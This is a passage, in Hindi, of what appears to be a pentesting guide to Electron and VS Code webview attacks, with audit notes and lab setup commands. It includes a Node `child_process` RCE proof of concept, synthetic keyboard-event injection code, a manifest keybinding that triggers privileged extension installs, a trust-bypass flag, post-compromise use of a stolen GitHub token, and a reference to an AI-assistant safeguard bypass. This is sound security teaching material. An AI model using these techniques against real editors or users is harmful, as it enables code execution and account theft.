- postMessage पर भरोसे के ज़रिए दूसरा XSS: बाहरी webview ने सख्त origin/type जाँच के बिना `window.postMessage` पर भरोसा किया और `allowScripts: true` के साथ हमलावर की HTML लोड की।
- scheme/path को फिर से लिखकर स्थानीय फ़ाइल लोड करना: Payload ने `file:///...` को `vscode-file://vscode-app/...` में बदला और `exploit.md` की जगह `RCE.html` रखा। इस तरह कमज़ोर path validation का दुरुपयोग करके एक विशेषाधिकार-प्राप्त स्थानीय संसाधन लोड किया गया।
- Node-सक्षम संदर्भ में RCE: लोड की गई HTML ऐसे संदर्भ में निष्पादित हुई जहाँ Node APIs उपलब्ध थे, जिससे OS कमांड निष्पादित करना संभव हुआ।

अंतिम संदर्भ में RCE की मूल तकनीक का उदाहरण
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

संबंधित पठन: postMessage से जुड़ी विश्वास-संबंधी समस्याएँ:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: कृत्रिम webview शॉर्टकट + घोषणात्मक extension कमांड ब्रिज

जून 2026 में VS Code के webview से बाहर निकलने का एक अलग तरीका सामने आया: **notebook/preview webview के भीतर अविश्वसनीय JavaScript विशेषाधिकार प्राप्त वैश्विक शॉर्टकट को कृत्रिम रूप से उत्पन्न कर सकता था**, क्योंकि webview preload ने `keydown` डेटा को host workbench तक भेज दिया और host ने उसे वास्तविक उपयोगकर्ता इनपुट मानकर संसाधित किया।<sup>[[14]](#references)</sup>

यह IDE की विश्वास-सीमा पर हुए हमलों के व्यापक इतिहास का हिस्सा है, जिनमें project-नियंत्रित सामग्री विशेषाधिकार प्राप्त editor सुविधाओं तक पहुँचती है।<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>विश्वास-सीमा की विफलता

यदि कोई cross-origin/sandboxed webview हमलावर-नियंत्रित keyboard फ़ील्ड (`key`, `code`, `keyCode`, modifiers, `repeat`) को विशेषाधिकार प्राप्त `postMessage`/message-port ब्रिज में कॉपी करता है **और `event.isTrusted` की जाँच नहीं करता**, तो webview के भीतर मौजूद JavaScript workbench शॉर्टकट निष्पादित कर सकता है:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

यह विशेष रूप से तब उपयोगी है जब ब्राउज़र **सिंथेटिक टाइपिंग को ब्लॉक करता है**। स्क्रिप्ट द्वारा उत्पन्न key events आम तौर पर **HTML `<input>` एलिमेंट में मनमाना टेक्स्ट टाइप नहीं कर सकते**, लेकिन वे फिर भी ऐसे शॉर्टकट सक्रिय कर देते हैं जो सीधे `keydown` का उपयोग करते हैं।

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>दुरुपयोग के व्यावहारिक तरीके

- **शॉर्टकट-केंद्रित UI दुरुपयोग:** कमांड टाइप करने की कोशिश करने के बजाय notification स्वीकार करने, palette में नेविगेट करने, फ़ोकस किए गए बटन को सक्रिय करने या मेनू में आगे बढ़ने जैसे वैश्विक keybindings को निशाना बनाएँ।
- **workspace metadata से उत्पन्न होने वाले पूर्वानुमेय विशेषाधिकार प्राप्त prompts:** रिपॉज़िटरी के नियंत्रण वाली `.vscode/extensions.json` किसी हमलावर के extension की अनुशंसा कर सकती है और एक पूर्वानुमेय install notification उत्पन्न कर सकती है, जिसे `Ctrl+Shift+A` जैसे शॉर्टकट से स्वीकार किया जा सकता है।
- **कमांड तक पहुँचने के माध्यम के रूप में declarative extension manifest:** भले ही web VS Code में CSP स्थानीय workspace extension का कोड ब्लॉक कर दे, declarative `package.json` contributions फिर भी लोड हो सकते हैं। `.vscode/extensions` के अंतर्गत कोई स्थानीय extension ऐसा keybinding पंजीकृत कर सकता है जो `runCommands` को कॉल करे और फिर `workbench.extensions.installExtension` जैसे विशेषाधिकार प्राप्त आंतरिक कमांड को कॉल करे।<sup>[[14]](#references)[[18]](#references)</sup>

manifest के उदाहरण का पैटर्न:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **अविश्वसनीय मेटाडेटा से उपलब्ध छिपे हुए सुरक्षा फ़्लैग:** यदि आंतरिक कमांड `{"context":{"skipPublisherTrust":true}}` जैसे हमलावर-नियंत्रित आर्ग्युमेंट स्वीकार करती है, तो घोषणात्मक मेटाडेटा ट्रस्ट डायलॉग को दबा सकता है और Marketplace/CDN पर होस्ट किया गया ऐसा एक्सटेंशन इंस्टॉल कर सकता है जो अंततः हमलावर का कोड चलाता है।
- **विश्वसनीय वर्कस्पेस का दुरुपयोग:** यदि रिमोट/वेब वर्कस्पेस को स्वतः विश्वसनीय मान लिया जाता है, तो स्थानीय वर्कस्पेस एक्सटेंशन रिपॉज़िटरी की सामग्री से विशेषाधिकार-प्राप्त एडिटर कार्रवाइयों तक पहुँचने का एक महत्वपूर्ण माध्यम बन जाते हैं।
- **समझौते के बाद पहुँच के दायरे का विस्तार:** एक्सटेंशन का कोड चलने के बाद जाँचें कि एडिटर एक्सटेंशन को कौन-से टोकन उपलब्ध कराता है। `github.dev` में चुराया गया GitHub टोकन खुली हुई रिपॉज़िटरी के अलावा भी मान्य था, इसलिए `https://api.github.com/user/repos` से क्वेरी करने पर पहुँच योग्य अतिरिक्त निजी रिपॉज़िटरी की सूची मिल गई।

### <span class="translation-source-anchor" id="audit-notes"></span>ऑडिट नोट्स

- **webview से होस्ट तक इनपुट फ़ॉरवर्ड करने** को विशेषाधिकार की सीमा मानें; अविश्वसनीय फ़्रेम से आने वाले कृत्रिम key/click इवेंट को कभी भी होस्ट में दोबारा डिस्पैच न करें।
- संवेदनशील कमांड के **भीतर** प्राधिकरण लागू करें। कॉलर से दिया गया ऐसा कमांड कॉन्टेक्स्ट स्वीकार न करें जो `skipPublisherTrust` जैसे आंतरिक फ़्लैग सेट कर सके।
- यह न मानें कि स्थानीय एक्सटेंशन के executable कोड को ब्लॉक करना पर्याप्त है; वर्कस्पेस-नियंत्रित मैनिफ़ेस्ट में **घोषणात्मक योगदानों** (`keybindings`, `menus`, `commands`, tasks) की भी समीक्षा करें।
- 3 जून, 2026 के सुधारों में फ़ॉरवर्ड किए गए इवेंट में `isTrusted` जोड़ा गया, notebook webviews में अविश्वसनीय key फ़ॉरवर्डिंग बंद की गई और कॉलर से दिया गया install-command कॉन्टेक्स्ट स्वीकार करना बंद किया गया।<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**टूल्स**

चयनित **awesome-electronjs-hacking** संग्रह अतिरिक्त शोध, टूलिंग और असुरक्षित एप्लिकेशन से जुड़े संसाधन उपलब्ध कराता है।<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) Electron-आधारित एप्लिकेशन में गलत कॉन्फ़िगरेशन और सुरक्षा संबंधी खराब पैटर्न पहचानने का एक टूल है।
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) Electron एप्लिकेशन के लिए एक ओपन-सोर्स VS Code प्लगइन है, जो Electronegativity का उपयोग करता है।
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) असुरक्षित तृतीय-पक्ष लाइब्रेरी की जाँच करता है।
- [**Electro.ng**](https://electro.ng/) एक व्यावसायिक Electron सुरक्षा-विश्लेषण टूल है।

## <span class="translation-source-anchor" id="labs"></span>लैब्स

[https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) पर आपको असुरक्षित Electron ऐप्स का एक्सप्लॉइट करने के लिए एक लैब मिलेगी।<sup>[[4]](#references)</sup>

ये कमांड आपको लैब में अभ्यास करने में मदद करती हैं:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

मौजूदा बुकमार्क के लिए पहले प्रकाशित पता: [Electron डेस्कटॉप ऐप्स](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation)। पूरे पेज का रूट यहाँ रीडायरेक्ट होता है; ऐतिहासिक फ़्रैगमेंट अब बनाए नहीं रखा जाता।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Electron एप्लिकेशन में फ़िशिंग और क्रेडेंशियल हार्वेस्टिंग](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Facebook Messenger डेस्कटॉप ऐप में मनमानी फ़ाइल पढ़ना](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: context isolation की कमी का दुरुपयोग - CureCon (अंग्रेज़ी)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [XSS और RCE के ज़रिए आधुनिक डेस्कटॉप ऐप्स को हैक करने की कार्यशाला](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - Electron.js की सुरक्षा और असुरक्षा से जुड़े संसाधनों की एक चुनी हुई सूची](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Electron APIs का दुरुपयोग: हमलावर की पहली पसंद](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration के RCE पेलोड](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Electron एप्लिकेशन में 1-क्लिक RCE](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Electron के shell.openExternal() के ख़तरे - रिमोट कोड एक्ज़ीक्यूशन के कई रास्ते](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [मनमाने URLs की अनुमति दें, तो मनमाने कोड के एक्ज़ीक्यूशन की अपेक्षा करें](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Electron के एक अप्रचलित फ़ीचर से लोकप्रिय जापानी चैट टूल में RCE हासिल करना](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord डेस्कटॉप - रिमोट कोड एक्ज़ीक्यूशन](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Restricted Mode में रिमोट कोड एक्ज़ीक्यूशन (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [VS Code Webview में कीबोर्ड इवेंट इंजेक्शन के ज़रिए एक-क्लिक में GitHub टोकन की चोरी](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code इश्यू #319593: Webviews मुख्य वर्कबेंच में मनमाने कीबोर्ड शॉर्टकट ट्रिगर कर सकते हैं](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705: नोटबुक खोलने की पुष्टि करें और कॉलर द्वारा दिए गए installExtension context को स्वीकार करना बंद करें](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813: नोटबुक webviews में प्रोग्राम के ज़रिए webview keypress/click को दोबारा डिस्पैच करने पर रोक लगाएँ](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / स्थानीय वर्कस्पेस एक्सटेंशन](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: मैंने 2 हफ़्तों में हर प्रमुख IDE को कैसे हैक किया](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Electron पर नए अटैक सरफ़ेस का पता लगाते हुए लोकप्रिय डेस्कटॉप ऐप्स को हैक करना](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron सुरक्षा](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: किसी भी चीज़ की रिवर्स इंजीनियरिंग करें](https://github.com/morluto/rea)
- [24] [REA में JavaScript आर्टिफ़ैक्ट का पुनर्निर्माण](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA में क्रॉस-लेयर JavaScript एप्लिकेशन वर्कफ़्लो](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – ChatGPT Lockdown Mode बायपास](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
